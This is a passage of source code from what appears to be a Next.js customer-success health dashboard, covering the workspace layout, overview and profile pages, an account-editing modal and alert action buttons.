        <div className="card"><div className="label">Red / Amber &amp; drops</div><div className="text-2xl font-semibold text-rose-600">{d.risks.length}</div><div className="text-xs text-slate-500">{d.risks.filter((r) => r.worsened).length} worsened this period</div></div>
        <div className="card"><div className="label">Open alerts</div><div className="text-2xl font-semibold text-rose-600">{d.alerts.length}</div><div className="text-xs text-slate-500">{d.alerts.filter((a) => a.severity === "red").length} Red · {d.alerts.filter((a) => a.status === "open").length} not yet acknowledged</div></div>
        <div className="card"><div className="label">Renewals ≤ {ctx.tenant.renewal_window_days} days</div><div className="text-2xl font-semibold">{d.renewals.length}</div><div className="text-xs text-slate-500">{d.renewals.filter((r) => r.account.status !== "green").length} not Green</div></div>
        <div className="card"><div className="label">Stale manual fields (&gt; {ctx.tenant.stale_days}d)</div><div className="text-2xl font-semibold text-amber-600">{d.stale.length}</div><div className="text-xs text-slate-500">across {new Set(d.stale.map((s) => s.account.id)).size} account(s)</div></div>
      </div>

      <section className="card p-0">
        <h2 className="h2 px-5 pt-4">1 · Red / Amber accounts and score drops</h2>
        {d.risks.length === 0 ? <div className="p-5"><Empty>Nothing at risk in your view.</Empty></div> : (
          <table className="table mt-2">
            <thead><tr><th>Account</th><th>Now</th><th>Period start</th><th>Change</th><th>Owner</th><th>Renewal</th><th>Top drivers</th><th>Recommended actions</th></tr></thead>
            <tbody>
              {d.risks.map((r) => (
                <tr key={r.account.id} className={r.worsened ? "bg-rose-50/50" : ""}>
                  <td><Link className="link font-medium" href={`/w/accounts/${r.account.id}`}>{r.account.name}</Link>{r.worsened && <div className="text-xs font-semibold text-rose-600">▼ status worsened</div>}</td>
                  <td><StatusBadge status={r.account.status} score={r.account.score} /></td>
                  <td>{r.prevStatus ? <StatusBadge status={r.prevStatus} score={r.prevScore} /> : <span className="text-xs text-slate-400">new / no baseline</span>}</td>
                  <td className={`font-mono text-sm ${r.delta != null && r.delta < 0 ? "text-rose-600" : ""}`}>{r.delta == null ? "—" : `${r.delta > 0 ? "+" : ""}${r.delta}`}</td>
                  <td className="text-xs">{r.account.owner_name ?? "—"}</td>
                  <td className="text-xs">{fmtDate(r.account.renewal_date)}</td>
                  <td className="max-w-sm text-xs text-slate-600">{r.drivers || "—"}</td>
                  <td className="max-w-sm text-xs text-indigo-700">{r.actions.length ? <ul className="list-disc space-y-0.5 pl-4">{r.actions.map((x, i) => <li key={i}>{x}</li>)}</ul> : <span className="text-slate-400">—</span>}</td>
                </tr>
              ))}
            </tbody>
          </table>
        )}
      </section>

      <section className="card p-0">
        <h2 className="h2 px-5 pt-4">2 · Open alerts</h2>
        <p className="muted px-5">Open and acknowledged alerts on the accounts in your view, worst first.</p>
        {d.alerts.length === 0 ? <div className="p-5"><Empty>No open alerts.</Empty></div> : <AlertsTable rows={d.alerts.slice(0, 300)} />}
        {d.alerts.length > 300 && <p className="muted px-5 pb-4">Showing 300 of {d.alerts.length}. Export for the full list.</p>}
      </section>

      <section className="card p-0">
        <h2 className="h2 px-5 pt-4">3 · Upcoming renewals</h2>
        {d.renewals.length === 0 ? <div className="p-5"><Empty>No renewals in the next {ctx.tenant.renewal_window_days} days.</Empty></div> : (
          <table className="table mt-2">
            <thead><tr><th>Account</th><th>Renewal</th><th>Days</th><th>Health</th><th>Owner</th></tr></thead>
            <tbody>
              {d.renewals.map((r) => (
                <tr key={r.account.id}>
                  <td><Link className="link font-medium" href={`/w/accounts/${r.account.id}`}>{r.account.name}</Link></td>
                  <td className="text-xs">{fmtDate(r.account.renewal_date)}</td>
                  <td className={`font-mono text-sm ${r.days <= 30 ? "font-semibold text-rose-600" : ""}`}>{r.days}</td>
                  <td><StatusBadge status={r.account.status} score={r.account.score} /></td>
                  <td className="text-xs">{r.account.owner_name ?? "—"}</td>
                </tr>
              ))}
            </tbody>
          </table>
        )}
      </section>

      <section className="card p-0">
        <h2 className="h2 px-5 pt-4">4 · Stale manual fields</h2>
        <p className="muted px-5">CSM &amp; Manager updatable fields never set or not refreshed in {ctx.tenant.stale_days} days.</p>
        {d.stale.length === 0 ? <div className="p-5"><Empty>All manual fields are fresh.</Empty></div> : (
          <table className="table mt-2">
            <thead><tr><th>Account</th><th>Field</th><th>Last updated</th><th>Owner</th></tr></thead>
            <tbody>
              {d.stale.slice(0, 300).map((s, i) => (
                <tr key={i}>
                  <td><Link className="link" href={`/w/accounts/${s.account.id}`}>{s.account.name}</Link></td>
                  <td>{s.metric}</td>
                  <td className="text-xs">{s.lastUpdated ? fmtDate(s.lastUpdated) : <span className="text-amber-700">Never</span>}</td>
                  <td className="text-xs">{s.account.owner_name ?? "—"}</td>
                </tr>
              ))}
            </tbody>
          </table>
        )}
        {d.stale.length > 300 && <p className="muted px-5 pb-4">Showing 300 of {d.stale.length}. Export for the full list.</p>}
      </section>
    </div>
  );
}
```

### app/w/layout.tsx

91 lines

```tsx
import Link from "next/link";
import { requireTenant } from "@/lib/auth";
import { db } from "@/lib/db";
import { countryCode } from "@/lib/countries";
import { NavLink } from "@/components/nav-link";
import { BrandLogo } from "@/components/BrandLogo";
import { HeaderAvatar } from "@/components/avatar";
import { exitImpersonationAction, logoutAction } from "@/app/actions/auth";
import { activeAlertCounts } from "@/lib/alerts";

export const dynamic = "force-dynamic";

export default async function WorkspaceLayout({ children }: { children: React.ReactNode }) {
  const ctx = await requireTenant();
  const s = db().prepare("SELECT brand_name FROM platform_settings WHERE id = 1").get() as { brand_name: string };
  const role = ctx.user.role_id
    ? (db().prepare("SELECT name FROM roles WHERE id = ?").get(ctx.user.role_id) as { name: string } | undefined)?.name
    : null;
  const roleLine = ctx.impersonating ? "Platform Super Admin" : [role, ctx.user.is_company_admin ? "Company Admin" : null].filter(Boolean).join(" · ");
  const headline = ctx.impersonating ? "Platform Super Admin" : ctx.user.designation || roleLine || ctx.user.email;
  const cc = countryCode(ctx.user.country);
  const alerts = activeAlertCounts(ctx);
  return (
    <div className="min-h-screen">
      {ctx.impersonating && (
        <div className="no-print sticky top-0 z-50 flex items-center justify-between gap-4 bg-amber-400 px-6 py-2 text-sm font-medium text-amber-950 shadow">
          <span>🔍 Inspecting Tenant: <strong>{ctx.tenant.name}</strong>{ctx.tenant.status === "suspended" && " (suspended)"} · all actions are recorded in the Platform Audit Log</span>
          <form action={exitImpersonationAction}><button className="rounded-md bg-amber-950 px-3 py-1 text-xs font-semibold text-amber-50 hover:bg-amber-900">Exit to Platform Console</button></form>
        </div>
      )}
      <div className="flex">
        <aside className="no-print sticky top-0 h-screen w-60 shrink-0 overflow-y-auto border-r border-slate-200 bg-white p-4">
          <Link href="/w" className="mb-1 flex items-center gap-2">
            <BrandLogo size={32} radius={6} title="" />
            <span className="font-semibold">{s.brand_name}</span>
          </Link>
          <p className="mb-5 truncate pl-10 text-xs text-slate-400">{ctx.tenant.name}</p>
          <nav className="space-y-1">
            <NavLink href="/w" exact>Overview</NavLink>
            <NavLink href="/w/dashboard">Dashboard</NavLink>
            <NavLink href="/w/accounts">Accounts</NavLink>
            <NavLink href="/w/alerts">
              <span className="flex items-center justify-between">Alerts
                {alerts.total > 0 && <span data-alert-badge={alerts.total} title={`${alerts.total} open or acknowledged alert(s): ${alerts.red} Red, ${alerts.yellow} Amber, ${alerts.info} Info`}
                  className={`rounded-full px-1.5 text-[11px] font-semibold tabular-nums ${alerts.red ? "bg-rose-600 text-white" : "bg-amber-100 text-amber-800"}`}>{alerts.total}</span>}
              </span>
            </NavLink>
            <NavLink href="/w/digest">Digest &amp; Action Report</NavLink>
          </nav>
          {ctx.isAdmin && (
            <>
              <p className="mb-1 mt-6 px-3 text-[11px] font-semibold uppercase tracking-wider text-slate-400">Company Admin</p>
              <nav className="space-y-1">
                <NavLink href="/w/admin/import">Import Excel / CSV</NavLink>
                <NavLink href="/w/admin/users">Users &amp; Access</NavLink>
                <NavLink href="/w/admin/org">Roles &amp; Business Units</NavLink>
                <NavLink href="/w/admin/metrics">Metric Registry</NavLink>
                <NavLink href="/w/admin/rules">Health Rules</NavLink>
                <NavLink href="/w/admin/settings">Scoring &amp; Schedule</NavLink>
                <NavLink href="/w/admin/audit">Company Audit Log</NavLink>
              </nav>
            </>
          )}
          <div className="mt-8 border-t border-slate-100 pt-4 text-xs text-slate-500">
            <div className="font-medium text-slate-700">{ctx.user.name}</div>
            <div className="truncate">{roleLine || ctx.user.email}</div>
            {!ctx.impersonating && <Link href="/w/profile" className="link mt-2 block">My profile</Link>}
            {!ctx.impersonating && <form action={logoutAction} className="mt-1"><button className="link text-xs">Sign out</button></form>}
          </div>
        </aside>
        <div className="min-w-0 flex-1">
          <header className="no-print flex h-14 items-center justify-end gap-3 border-b border-slate-200 bg-white/90 px-8 backdrop-blur" aria-label="Signed-in user">
            <div className="min-w-0 text-right leading-tight">
              <div className="truncate text-sm font-semibold text-slate-800">{ctx.user.name}</div>
              <div className="flex items-center justify-end gap-1.5 text-xs text-slate-500">
                <span className="truncate">{headline}</span>
                {ctx.user.country && (
                  <span title={ctx.user.country} className="rounded bg-slate-100 px-1.5 py-px text-[10px] font-semibold tracking-wide text-slate-600 ring-1 ring-inset ring-slate-200">
                    {cc ?? ctx.user.country}
                  </span>
                )}
              </div>
            </div>
            <HeaderAvatar url={ctx.user.avatar_url} name={ctx.user.name} href={ctx.impersonating ? null : "/w/profile"} />
          </header>
          <main className="min-w-0 p-8">{children}</main>
        </div>
      </div>
    </div>
  );
}
```

### app/w/page.tsx

119 lines

```tsx
import Link from "next/link";
import { requireTenant } from "@/lib/auth";
import { scopedAccounts } from "@/lib/queries";
import { buTree } from "@/lib/bu";
import { PageHeader, StatusBadge, Empty, fmtDate } from "@/components/ui";
import { addDays, todayIn } from "@/lib/dates";

export default async function Overview() {
  const ctx = await requireTenant();
  const rows = scopedAccounts(ctx);
  const c = { green: 0, yellow: 0, red: 0, none: 0 };
  rows.forEach((r) => (r.status ? c[r.status]++ : c.none++));
  const scored = rows.filter((r) => r.score != null);
  const avg = scored.length ? Math.round(scored.reduce((s, r) => s + (r.score ?? 0), 0) / scored.length) : null;
  const today = todayIn(); // calendar date in India, not UTC
  const win = ctx.tenant.renewal_window_days;
  const horizon = addDays(today, win);
  const renewals = rows.filter((r) => r.renewal_date && r.renewal_date >= today && r.renewal_date <= horizon);
  const atRiskRenewals = renewals.filter((r) => r.status === "red" || r.status === "yellow");
  const risks = rows.filter((r) => r.status === "red" || r.status === "yellow").slice(0, 10);

  // Business units: each unit's row rolls up the accounts of all of its child sub-units.
  const tree = buTree(ctx.tenant.id);
  const direct = new Map<number | null, { g: number; y: number; r: number; n: number }>();
  rows.forEach((r) => {
    const e = direct.get(r.bu_id) ?? { g: 0, y: 0, r: 0, n: 0 };
    e.n++; if (r.status === "green") e.g++; if (r.status === "yellow") e.y++; if (r.status === "red") e.r++;
    direct.set(r.bu_id, e);
  });
  const rolled = tree.map((b) => {
    const t = { g: 0, y: 0, r: 0, n: 0 };
    for (const d of tree) if (d.id === b.id || d.path.includes(b.id)) {
      const e = direct.get(d.id); if (e) { t.g += e.g; t.y += e.y; t.r += e.r; t.n += e.n; }
    }
    return { b, t };
  }).filter((x) => x.t.n > 0);
  const unassigned = direct.get(null);

  const Tile = ({ label, value, tone, sub, href, hint }: { label: string; value: string | number; tone?: string; sub?: string; href: string; hint: string }) => (
    <Link
      href={href} title={hint} aria-label={`${label}: ${value}. ${hint}`}
      className="card group block cursor-pointer transition hover:-translate-y-0.5 hover:border-indigo-300 hover:shadow-md focus-visible:outline-2 focus-visible:outline-indigo-500"
    >
      <div className="label flex items-center justify-between">{label}<span className="text-slate-300 transition group-hover:text-indigo-500" aria-hidden="true">→</span></div>
      <div className={`text-2xl font-semibold ${tone ?? "text-slate-900"}`}>{value}</div>
      {sub && <div className="mt-1 text-xs text-slate-500">{sub}</div>}
    </Link>
  );
  const pct = (n: number) => (rows.length ? `${Math.round((n / rows.length) * 100)}%` : undefined);

  return (
    <div className="max-w-6xl">
      <PageHeader title="Overview" subtitle={ctx.isAdmin ? "All accounts in the company." : "Your book, your team's books and any accounts or units shared with you."} />
      {rows.length === 0 ? (
        <Empty>
          No accounts in your view yet.{" "}
          {ctx.isAdmin ? <>Start by <Link className="link" href="/w/admin/import">importing a spreadsheet</Link> or <Link className="link" href="/w/accounts">adding accounts manually</Link>.</> : "Ask your Company Admin to assign accounts to you."}
        </Empty>
      ) : (
        <>
          <div className="mb-6 grid grid-cols-2 gap-4 md:grid-cols-5">
            <Tile label="Accounts in view" value={rows.length} sub={avg != null ? `Avg score ${avg}` : undefined} href="/w/accounts" hint="Open all accounts in your view" />
            <Tile label="Green" value={c.green} tone="text-emerald-600" sub={pct(c.green)} href="/w/accounts?status=green" hint="Open Green accounts" />
            <Tile label="Amber" value={c.yellow} tone="text-amber-600" sub={pct(c.yellow)} href="/w/accounts?status=amber" hint="Open Amber accounts" />
            <Tile label="Red" value={c.red} tone="text-rose-600" sub={pct(c.red)} href="/w/accounts?status=red" hint="Open Red accounts" />
            <Tile label={`Renewals ≤ ${win}d`} value={renewals.length} sub={`${atRiskRenewals.length} at risk`} tone={atRiskRenewals.length ? "text-rose-600" : undefined} href={`/w/accounts?renewal=${win}d`} hint={`Open accounts renewing in the next ${win} days`} />
          </div>
          <div className="grid gap-6 lg:grid-cols-3">
            <div className="card p-0 lg:col-span-2">
              <div className="flex items-center justify-between px-5 pt-4"><h2 className="h2">Top risks</h2><Link className="link text-sm" href="/w/digest">Full action report →</Link></div>
              {risks.length === 0 ? <p className="muted p-5">No Red or Amber accounts. 🎉</p> : (
                <table className="table mt-2">
                  <thead><tr><th>Account</th><th>Health</th><th>Owner</th><th>Renewal</th><th>Top driver</th></tr></thead>
                  <tbody>
                    {risks.map((r) => {
                      const ex = r.explain_json ? JSON.parse(r.explain_json) : null;
                      const top = ex?.fired?.slice().sort((a: { points: number }, b: { points: number }) => a.points - b.points)[0];
                      return (
                        <tr key={r.id}>
                          <td><Link className="link font-medium" href={`/w/accounts/${r.id}`}>{r.name}</Link></td>
                          <td><StatusBadge status={r.status} score={r.score} /></td>
                          <td className="text-xs">{r.owner_name ?? "—"}</td>
                          <td className="text-xs">{fmtDate(r.renewal_date)}</td>
                          <td className="text-xs text-slate-600">{top ? `${top.name} (${top.points})` : "—"}</td>
                        </tr>
                      );
                    })}
                  </tbody>
                </table>
              )}
            </div>
            <div className="card p-0">
              <h2 className="h2 px-5 pt-4">By internal business unit</h2>
              <p className="px-5 text-xs text-slate-500">Your own teams / regions. Parent units include their sub-units.</p>
              <table className="table mt-2">
                <thead><tr><th>Unit</th><th className="text-right">G</th><th className="text-right">A</th><th className="text-right">R</th></tr></thead>
                <tbody>
                  {rolled.map(({ b, t }) => (
                    <tr key={b.id}>
                      <td style={{ paddingLeft: 12 + b.depth * 14 }}>
                        {b.depth > 0 && <span className="mr-1 text-slate-300">└</span>}
                        <Link className="link" href={`/w/accounts?bu=${b.id}`}>{b.name}</Link> <span className="text-xs text-slate-400">({t.n})</span>
                      </td>
                      <td className="text-right text-emerald-600">{t.g}</td><td className="text-right text-amber-600">{t.y}</td><td className="text-right font-semibold text-rose-600">{t.r}</td>
                    </tr>
                  ))}
                  {unassigned && (
                    <tr><td><Link className="link" href="/w/accounts?bu=none">Unassigned</Link> <span className="text-xs text-slate-400">({unassigned.n})</span></td>
                      <td className="text-right text-emerald-600">{unassigned.g}</td><td className="text-right text-amber-600">{unassigned.y}</td><td className="text-right font-semibold text-rose-600">{unassigned.r}</td></tr>
                  )}
                </tbody>
              </table>
            </div>
          </div>
        </>
      )}
    </div>
  );
}
```

### app/w/profile/page.tsx

69 lines

```tsx
import { requireTenant } from "@/lib/auth";
import { db } from "@/lib/db";
import { GENDERS } from "@/lib/avatars";
import { PageHeader } from "@/components/ui";
import { ActionForm, PasswordInput, Submit } from "@/components/forms";
import { AvatarPicker } from "@/components/avatar-picker";
import { CountrySelect } from "@/components/country-select";
import { changeOwnPasswordAction } from "@/app/actions/auth";
import { updateOwnProfileAction } from "@/app/actions/profile";
import { todayIn } from "@/lib/dates";

export default async function Profile() {
  const ctx = await requireTenant();
  const u = ctx.user;
  const info = db().prepare(
    `SELECT r.name role, b.name bu, m.name manager, m.email manager_email FROM users u
     LEFT JOIN roles r ON r.id = u.role_id LEFT JOIN business_units b ON b.id = u.bu_id
     LEFT JOIN users m ON m.id = u.reports_to AND m.tenant_id = u.tenant_id WHERE u.id = ?`
  ).get(u.id) as { role: string | null; bu: string | null; manager: string | null; manager_email: string | null } | undefined;
  const today = todayIn();

  return (
    <div className="max-w-3xl space-y-6">
      <PageHeader title="My profile" subtitle={ctx.impersonating ? "You are inspecting a tenant: this page edits your own Super Admin profile." : undefined} />
      <div className="card grid grid-cols-2 gap-3 text-sm md:grid-cols-3">
        <div><div className="label">Name</div>{u.name}</div>
        <div className="min-w-0"><div className="label">Email</div><div className="truncate">{u.email}</div></div>
        <div><div className="label">Role</div>{info?.role ?? (u.is_company_admin ? "Company Admin" : "—")}</div>
        <div><div className="label">Business Unit</div>{info?.bu ?? "—"}</div>
      </div>

      <AvatarPicker name={u.name} current={u.avatar_url} />

      <div className="card">
        <h2 className="h2">Personal &amp; employment details</h2>
        <p className="muted mb-4">Your designation and country also appear in the top-right corner. Your reporting manager is set by a Company Admin.</p>
        <ActionForm action={updateOwnProfileAction} className="grid gap-4 md:grid-cols-2">
          <div><label className="label" htmlFor="p-designation">Employee designation</label>
            <input id="p-designation" name="designation" defaultValue={u.designation ?? ""} maxLength={100} placeholder="e.g. Senior Customer Success Manager" className="input" /></div>
          <div><label className="label" htmlFor="p-joining">Employee joining date</label>
            <input id="p-joining" name="joining_date" type="date" defaultValue={u.joining_date ?? ""} className="input" /></div>
          <div className="md:col-span-2"><div className="label">Reporting manager</div>
            <div className="rounded-md border border-slate-200 bg-slate-50 px-3 py-1.5 text-sm text-slate-700">
              {info?.manager ? <>{info.manager} <span className="text-slate-500">· {info.manager_email}</span></> : "Top of hierarchy"}
            </div></div>
          <div><label className="label" htmlFor="p-dob">Date of birth</label>
            <input id="p-dob" name="date_of_birth" type="date" max={today} defaultValue={u.date_of_birth ?? ""} className="input" /></div>
          <div><label className="label" htmlFor="p-gender">Gender</label>
            {/* key: after a save React resets the form, and a <select> only takes a new defaultValue when it remounts */}
            <select key={`g-${u.gender ?? ""}`} id="p-gender" name="gender" defaultValue={u.gender ?? ""} className="input">
              <option value="">—</option>
              {GENDERS.map((g) => <option key={g} value={g}>{g}</option>)}
            </select></div>
          <div><label className="label" htmlFor="p-country">Location / Country</label><CountrySelect key={`c-${u.country ?? ""}`} id="p-country" defaultValue={u.country} /></div>
          <div className="flex items-end md:col-span-2"><Submit>Save details</Submit></div>
        </ActionForm>
      </div>

      <div className="card">
        <h2 className="h2 mb-3">Change password</h2>
        <ActionForm action={changeOwnPasswordAction} resetOnSuccess className="grid gap-3 md:grid-cols-2">
          <div><label className="label">Current password</label><input name="current" type="password" className="input" required /></div>
          <PasswordInput name="next" label="New password" />
          <div className="md:col-span-2"><Submit>Update password</Submit></div>
        </ActionForm>
      </div>
    </div>
  );
}
```

## Part 3: components/

### components/account-modal.tsx

187 lines

```tsx
"use client";
import { useState } from "react";
import { ActionForm, Submit } from "./forms";
import { MetricInput, type MetricLite } from "./metric-input";
import { saveAccountAction } from "@/app/actions/accounts";
import { daysUntil, isDaysToRenewal, renewalCountdownText } from "@/lib/renewal";
import { CHILD_DIMENSIONS, SEGMENT_SUGGESTIONS } from "@/lib/hierarchy-shared";
import { COUNTRIES } from "@/lib/countries";

interface Opt { id: number; name: string; label?: string }
export interface ParentOpt { id: number; name: string; owner_id: number | null; owner_name: string | null; dimension: string | null; segments: string[] }

export function AccountModal({
  account, owners, bus, parents = [], metrics, values, canManage, buttonLabel, buttonClass = "btn-primary",
}: {
  account?: {
    id: number; name: string; owner_id: number | null; bu_id: number | null; renewal_date: string | null;
    parent_account_id?: number | null; child_dimension_type?: string | null; child_segment_label?: string | null; child_count?: number;
  };
  owners: Opt[]; bus: Opt[]; parents?: ParentOpt[]; metrics: MetricLite[]; values: Record<number, string>; canManage: boolean;
  buttonLabel: string; buttonClass?: string;
}) {
  const [open, setOpen] = useState(false);
  const daysMetric = metrics.find(isDaysToRenewal);
  const [renewal, setRenewal] = useState(account?.renewal_date ?? "");
  // typed Days to Renewal, used only while there is no Renewal Date (with one, the value is the countdown)
  const [days, setDays] = useState(daysMetric ? values[daysMetric.id] ?? "" : "");
  const countdown = daysUntil(renewal);

  // ---- customer hierarchy + CSM inheritance ----
  const kids = account?.child_count ?? 0;
  const [role, setRole] = useState<"top" | "child">(account?.parent_account_id ? "child" : "top");
  const [parentId, setParentId] = useState(account?.parent_account_id ? String(account.parent_account_id) : "");
  const [owner, setOwner] = useState(account?.owner_id != null ? String(account.owner_id) : "");
  const [inherited, setInherited] = useState(false);
  const [dimension, setDimension] = useState(account?.child_dimension_type ?? "");
  const parent = parents.find((p) => String(p.id) === parentId);
  // the parent's CSM may sit outside the actor's team: still offer it so the inherited default can be kept
  const ownerOpts = parent?.owner_id != null && !owners.some((o) => o.id === parent.owner_id)
    ? [...owners, { id: parent.owner_id, name: `${parent.owner_name ?? `#${parent.owner_id}`} (Parent CSM)` }] : owners;
  const isException = role === "child" && parent && parent.owner_id != null && owner !== "" && owner !== String(parent.owner_id);
  const ownerChanged = !!account && owner !== (account.owner_id != null ? String(account.owner_id) : "");
  const segOptions = parent
    ? [...new Set([...parent.segments, ...(parent.dimension === "Geography" ? COUNTRIES.map((c) => c.name) : SEGMENT_SUGGESTIONS[parent.dimension ?? ""] ?? [])])]
    : [];

  function pickParent(v: string) {
    setParentId(v);
    const p = parents.find((x) => String(x.id) === v);
    // default the Child's CSM to the Parent's CSM; the admin can still override below as an exception
    if (p && p.owner_id != null) { setOwner(String(p.owner_id)); setInherited(true); }
    else setInherited(false);
  }
  function pickRole(r: "top" | "child") {
    setRole(r);
    if (r === "child" && parentId) pickParent(parentId);
    else setInherited(false);
  }


  return (
    <>
      <button type="button" className={buttonClass} onClick={() => setOpen(true)}>{buttonLabel}</button>
      {open && (
        <div className="fixed inset-0 z-40 flex items-start justify-center overflow-y-auto bg-slate-900/40 p-6" onClick={() => setOpen(false)}>
          <div className="w-full max-w-2xl rounded-xl bg-white p-6 shadow-2xl" onClick={(e) => e.stopPropagation()}>
            <div className="mb-4 flex items-center justify-between">
              <h2 className="h2">{account ? `Edit ${account.name}` : "New account"}</h2>
              <button className="btn-ghost" onClick={() => setOpen(false)}>✕</button>
            </div>
            <ActionForm action={saveAccountAction.bind(null, account?.id ?? null)} className="space-y-4">
              {canManage && (
                <>
                  <div className="grid grid-cols-2 gap-3">
                    <div className="col-span-2"><label className="label" htmlFor="acc-name">Account name</label><input id="acc-name" name="name" defaultValue={account?.name ?? ""} required className="input" /></div>
                  </div>

                  <fieldset className="rounded-md border border-slate-200 bg-slate-50 p-3">
                    <legend className="px-1 text-sm font-semibold">Customer account hierarchy</legend>
                    <p className="mb-2 text-xs text-slate-500">Mirror the customer&apos;s own structure: a parent company and its regional, business-unit or vertical subsidiaries. (Your internal Business Unit is set separately below.)</p>
                    <input type="hidden" name="hierarchy_role" value={role} />
                    <div className="mb-3 flex flex-wrap gap-4 text-sm" role="radiogroup" aria-label="Account hierarchy role">
                      <label className="flex items-center gap-1.5"><input type="radio" name="hierarchy_role_ui" checked={role === "top"} onChange={() => pickRole("top")} /> Top-level / Parent account</label>
                      <label className={`flex items-center gap-1.5 ${kids > 0 ? "text-slate-400" : ""}`} title={kids > 0 ? "This account already has child accounts" : undefined}>
                        <input type="radio" name="hierarchy_role_ui" checked={role === "child"} disabled={kids > 0} onChange={() => pickRole("child")} /> Child account
                      </label>
                    </div>
                    {role === "top" ? (
                      <div>
                        <label className="label" htmlFor="acc-dim">Child accounts are categorized by <span className="font-normal text-slate-400">(optional)</span></label>
                        <input id="acc-dim" name="child_dimension_type" list="dim-suggestions" value={dimension} onChange={(e) => setDimension(e.target.value)} maxLength={40} placeholder="e.g. Geography, Region, Industry Vertical, or your own" className="input" />
                        <datalist id="dim-suggestions">{CHILD_DIMENSIONS.map((d) => <option key={d} value={d} />)}</datalist>
                        {kids > 0 && <p className="mt-1 text-xs text-slate-500">Parent of {kids} child account(s).</p>}
                      </div>
                    ) : (
                      <div className="grid grid-cols-2 gap-3">
                        <div><label className="label" htmlFor="acc-parent">Parent account</label>
                          <select id="acc-parent" name="parent_account_id" value={parentId} onChange={(e) => pickParent(e.target.value)} required className="input">
                            <option value="">Choose a parent…</option>
                            {parents.map((p) => <option key={p.id} value={p.id}>{p.name}</option>)}
                          </select>
                          {parents.length === 0 && <p className="mt-1 text-xs text-amber-700">No top-level accounts in your view yet.</p>}
                        </div>
                        <div><label className="label" htmlFor="acc-seg">Child segment / slice{parent?.dimension ? ` (${parent.dimension})` : ""}</label>
                          <input id="acc-seg" name="child_segment_label" list="seg-suggestions" defaultValue={account?.child_segment_label ?? ""} maxLength={60} placeholder="e.g. Germany, North, Automobile" className="input" />
                          <datalist id="seg-suggestions">{segOptions.map((s) => <option key={s} value={s} />)}</datalist>
                        </div>
                      </div>
                    )}
                  </fieldset>

                  <div className="grid grid-cols-2 gap-3">
                    <div><label className="label" htmlFor="acc-owner">Account owner / CSM</label>
                      <select id="acc-owner" name="owner_id" value={owner} onChange={(e) => { setOwner(e.target.value); setInherited(false); }} className="input">
                        <option value="">Unassigned</option>
                        {ownerOpts.map((o) => <option key={o.id} value={o.id}>{o.name}</option>)}
                      </select>
                      {role === "child" && parent && inherited && owner === String(parent.owner_id) && (
                        <p className="mt-1 text-xs text-indigo-600">Defaulted to Parent Account CSM — you can override below as an exception.</p>
                      )}
                      {isException && <p className="mt-1 text-xs text-amber-700">Exception CSM: differs from the Parent account&apos;s CSM ({parent?.owner_name ?? "unassigned"}). The Parent owner still sees this account.</p>}
                      {account && kids > 0 && role === "top" && ownerChanged && (
                        <label className="mt-2 flex items-start gap-2 text-xs">
                          <input type="checkbox" name="cascade_children" value="1" defaultChecked className="mt-0.5" />
                          <span>Also update child accounts that currently share this CSM <span className="text-slate-400">(children assigned to a different, exception CSM are left alone)</span></span>
                        </label>
                      )}
                    </div>
                    <div><label className="label" htmlFor="acc-bu">Internal Business Unit <span className="font-normal text-slate-400">(your team)</span></label>
                      <select id="acc-bu" name="bu_id" defaultValue={account?.bu_id ?? ""} className="input">
                        <option value="">—</option>
                        {bus.map((o) => <option key={o.id} value={o.id}>{o.label ?? o.name}</option>)}
                      </select></div>
                    <div><label className="label" htmlFor="renewal_date">Renewal date</label>
                      <input id="renewal_date" name="renewal_date" type="date" value={renewal} onChange={(e) => setRenewal(e.target.value)} className="input" />
                      {countdown != null && <p className={`mt-1 text-xs ${countdown < 0 ? "text-red-600" : "text-slate-500"}`}>Renewal {renewalCountdownText(countdown)}{daysMetric ? ` · ${daysMetric.name} follows this date` : ""}</p>}
                    </div>
                  </div>
                </>
              )}
              {metrics.length > 0 && (
                <div>
                  <h3 className="mb-2 text-sm font-semibold">Health metrics</h3>
                  <div className="grid grid-cols-2 gap-3">
                    {metrics.map((m) => (
                      <div key={m.id}>
                        <label className="label" htmlFor={`metric_${m.id}`}>{m.name}{m.id === daysMetric?.id && countdown != null ? " (automatic)" : !m.editable && " (import / admin only)"}</label>
                        {m.id === daysMetric?.id && countdown != null ? (
                          // counted from the Renewal Date: shown, never submitted, so it cannot be typed over
                          <>
                            <div id={`metric_${m.id}`} role="status" aria-live="polite"
                              className={`input flex items-center justify-between bg-slate-50 ${countdown < 0 ? "text-red-700" : "text-slate-700"}`}>
                              <span className="font-medium tabular-nums">{countdown}</span>
                              <span className="text-xs text-indigo-600">⟳ from Renewal Date</span>
                            </div>
                            <p className="mt-1 text-xs text-slate-500">
                              {countdown < 0 ? `Renewal date ${renewalCountdownText(countdown)}. ` : "Counts down by itself every day. "}
                              {canManage ? "Change the Renewal Date above to change it." : "Ask an admin or manager to change the Renewal Date."}
                            </p>
                          </>
                        ) : m.id === daysMetric?.id ? (
                          <>
                            <input
                              id={`metric_${m.id}`} name={`metric_${m.id}`} type="number" step="1" className="input"
                              value={days} onChange={(e) => setDays(e.target.value)} disabled={!m.editable}
                            />
                            {m.editable && <p className="mt-1 text-xs text-slate-500">No Renewal Date yet, so this number stays as typed.{canManage ? " Set a Renewal Date above and it will count down by itself." : ""}</p>}
                          </>
                        ) : (
                          <MetricInput m={m} name={`metric_${m.id}`} defaultValue={values[m.id] ?? ""} />
                        )}
                      </div>
                    ))}
                  </div>
                </div>
              )}
              <div className="flex justify-end gap-2">
                <button type="button" className="btn-secondary" onClick={() => setOpen(false)}>Close</button>
                <Submit>Save</Submit>
              </div>
            </ActionForm>
          </div>
        </div>
      )}
    </>
  );
}
```

### components/alert-actions.tsx

51 lines

```tsx
"use client";
import { useState } from "react";
import { ActionForm, Submit } from "./forms";
import { acknowledgeAlertAction, reopenAlertAction, resolveAlertAction, suppressAlertAction } from "@/app/actions/alerts";
import { RESOLUTION_TYPES, SUPPRESS_REASONS, type AlertStatus } from "@/lib/alert-shared";

/**
 * The buttons for one alert. Resolve and Suppress open a small form that needs a reason and notes.
 * Give it key={`${id}-${status}`} so it starts closed again after the status changes.
 */
export function AlertActions({ id, status, compact = false }: { id: number; status: AlertStatus; compact?: boolean }) {
  const [mode, setMode] = useState<"resolve" | "suppress" | null>(null);
  const btn = "rounded border border-slate-300 bg-white px-2 py-0.5 text-xs font-medium text-slate-700 hover:bg-slate-50";
  return (
    <div className={compact ? "space-y-1" : "space-y-2"}>
      <div className="flex flex-wrap gap-1">
        {status === "open" && <ActionForm action={acknowledgeAlertAction.bind(null, id)}><Submit className={btn} pendingText="…">Acknowledge</Submit></ActionForm>}
